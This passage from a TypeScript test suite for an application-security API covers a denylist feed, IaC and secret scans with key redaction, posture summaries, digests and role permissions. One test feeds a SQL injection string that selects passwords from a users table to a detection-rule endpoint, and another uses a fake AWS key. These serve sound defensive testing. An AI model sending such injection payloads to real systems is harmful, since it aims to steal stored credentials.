    expect(doc).toMatchObject({ enabled: true, version: etag.slice(7, 23), entries: [{ value: '198.51.100.0/24', expiresAt: null }, { value: '2001:db8::1' }, { value: '203.0.113.10', expiresAt: expect.any(String) }] });
    expect((await feed('yaml')).statusCode).toBe(400);
    expect((await s.opsvorn.app.inject({ method: 'GET', url: '/appsec/v1/denylist?format=text' })).statusCode).toBe(401);
    const preview = await s.call('GET', '/appsec/denylist/export?format=text', { cookie: viewer });
    expect(preview.body).toBe('198.51.100.0/24\n2001:db8::1\n203.0.113.10\n');

    // Proxies poll with an API key.
    const { token } = await s.ok<{ token: string }>('POST', '/api-keys', { body: { name: 'edge', role: 'viewer' } });
    expect((await feed('text', { authorization: `Bearer ${token}` })).statusCode).toBe(200);

    expect((await s.call('DELETE', `/appsec/denylist/${botnet.id}`)).statusCode).toBe(204);
    const after = await feed('nginx', { cookie: '', 'if-none-match': etag });
    expect(after.statusCode).toBe(200);
    expect(after.body).toContain(': 2 entries');
    expect((await s.call('DELETE', `/appsec/denylist/${botnet.id}`)).statusCode).toBe(404);
  });
});

describe('IaC and secret scans', () => {
  it('scans artifacts, keeps secrets redacted and fixes what disappears', async () => {
    const res = await raw('POST', '/appsec/scans?kind=iac&service=checkout&filename=deploy/web.yaml', K8S, { type: 'application/yaml' });
    expect(res.statusCode).toBe(201);
    const iac = res.json<ScanResult>();
    expect(iac.scan).toMatchObject({ kind: 'iac', service: 'checkout', filename: 'deploy/web.yaml', format: 'kubernetes', source: 'ui' });
    expect(iac.issues.map((i) => i.rule)).toContain('K8S-PRIVILEGED');
    expect(iac.findings.opened).toBe(iac.issues.length);
    const hardened = K8S.replace('nginx:latest', 'nginx:1.27.3').replace('privileged: true', 'privileged: false');
    const rescan = await raw('POST', '/appsec/scans?kind=iac&service=checkout&filename=deploy/web.yaml&source=ci', hardened);
    expect(rescan.json<ScanResult>()).toMatchObject({ scan: { source: 'ci' }, findings: { fixed: 2 } });
    expect((await raw('POST', '/appsec/scans?kind=iac&service=checkout', 'just some text')).statusCode).toBe(400);

    const secret = 'AKIAZ7Q3K5M2N8P4R6T1';
    const sec = await s.ok<ScanResult>('POST', '/appsec/scans', { body: { kind: 'secrets', service: 'checkout', filename: 'config/app.env', content: `aws_access_key_id = ${secret}\n` } });
    expect(sec.issues).toEqual([expect.objectContaining({ rule: 'aws-access-key-id', line: 1, preview: 'AKIA••••••••' })]);
    expect(sec.findings.opened).toBe(1);
    const list = await findings('kind=secret');
    expect(list.total).toBe(1);
    expect(JSON.stringify(list)).not.toContain(secret.slice(4));
    expect(JSON.stringify(await s.ok('GET', `/appsec/findings/${list.findings[0]!.id}`))).not.toContain(secret.slice(4));

    const scans = await s.ok<{ scans: Array<{ kind: string }>; total: number }>('GET', '/appsec/scans?kind=iac');
    expect(scans.total).toBe(2);
  });

  it('exposes the rules and tries payloads against them', async () => {
    const rules = await s.ok<{ attack: Array<{ id: string }>; iac: Array<{ id: string }>; secrets: Array<{ id: string }> }>('GET', '/appsec/rules', { cookie: viewer });
    expect(rules.attack).toHaveLength(12);
    expect(rules.iac.map((r) => r.id)).toContain('K8S-PRIVILEGED');
    expect(rules.secrets.map((r) => r.id)).toContain('aws-access-key-id');
    const tried = await s.ok<{ matches: Array<{ rule: string; location: string }> }>('POST', '/appsec/rules/test', { body: { url: `/search?q=${encodeURIComponent('1 UNION SELECT password FROM users')}` }, cookie: viewer });
    expect(tried.matches).toEqual([expect.objectContaining({ rule: 'sqli', location: 'query:q' })]);
    expect((await s.ok('POST', '/appsec/rules/test', { body: { path: '/health' } })).matches).toEqual([]);
  });
});

describe('overview, settings, digest and permissions', () => {
  it('summarizes the posture', async () => {
    const o = await s.ok<AppsecOverview>('GET', '/appsec/overview', { cookie: viewer });
    expect(o.findings.open).toBeGreaterThanOrEqual(4);
    expect(o.findings.severity.critical).toBeGreaterThanOrEqual(2);
    expect(o.attacks.openSignals).toBe(2);
    expect(o.attacks.blocked).toBe(2);
    // GET /search only exists in attack traffic, so it is a second shadow endpoint.
    expect(o.api).toMatchObject({ shadow: 2, zombie: 1, orphan: 1 });
    expect(o.sbom.services).toBe(3);
    expect(o.osv).toMatchObject({ mode: 'offline', vulns: 2 });
    expect(o.topVulnerabilities.map((v) => v.ruleId)).toContain(DJANGO_VULN.id);

    const st = await s.ok<AppsecSettingsResponse>('GET', '/appsec/settings', { cookie: viewer });
    expect(st.settings).toMatchObject({ osvMode: 'offline', pagingServiceId: oncall.id, detection: { bruteForceThreshold: 3 }, denylist: { enabled: true } });
    expect(st.status.scanner.lastRunAt).toEqual(expect.any(String));
    expect(st.status.osv.vulns).toBe(2);
    expect(st.services).toEqual(expect.arrayContaining([{ id: oncall.id, name: 'Security On-call' }]));
  });

  it('previews the digest and requires channels to send it', async () => {
    const preview = await s.ok<{ title: string; text: string; fields: Array<{ name: string }> }>('GET', '/appsec/digest/preview', { cookie: viewer });
    expect(preview.title).toBe('Weekly application security digest');
    expect(preview.fields.length).toBeGreaterThan(0);
    const send = await s.call('POST', '/appsec/digest/send', { body: {} });
    expect(send.statusCode).toBe(400);
    expect(send.json().error).toMatch(/notification channel/);
    expect((await s.call('PUT', '/appsec/settings', { body: { digest: { channelIds: [MISSING] } } })).statusCode).toBe(400);
  });

  it('enforces roles and tags CI uploads', async () => {
    const lock = 'flask==2.3.2\n';
    expect((await raw('POST', '/appsec/sboms?service=search&filename=requirements.txt', lock, { cookie: viewer })).statusCode).toBe(403);
    expect((await s.call('POST', '/appsec/scans', { body: { kind: 'secrets', content: 'x' }, cookie: viewer })).statusCode).toBe(403);
    expect((await s.call('PATCH', `/appsec/signals/${MISSING}`, { body: { status: 'resolved' }, cookie: viewer })).statusCode).toBe(403);
    for (const [method, url] of [
      ['PUT', '/appsec/settings'],
      ['POST', '/appsec/scanner/run'],
      ['POST', '/appsec/osv/sync'],
      ['POST', '/appsec/digest/send'],
    ] as const) {
      expect((await s.call(method, url, { body: {}, cookie: responder.cookie })).statusCode, `${method} ${url}`).toBe(403);
    }
    expect((await s.call('GET', '/appsec/findings', { cookie: null })).statusCode).toBe(401);

    const { token } = await s.ok<{ token: string }>('POST', '/api-keys', { body: { name: 'ci', role: 'responder' } });
    const ci = await raw('POST', '/appsec/sbom?service=search&filename=requirements.txt&source=ci', lock, { token });
    expect(ci.statusCode).toBe(201);
    expect(ci.json<SbomIngestResult>().sbom.source).toBe('ci');
    const api = await raw('POST', '/appsec/sboms?service=search&filename=requirements.txt', lock, { token });
    expect(api.json<SbomIngestResult>().sbom.source).toBe('api');
  });
});
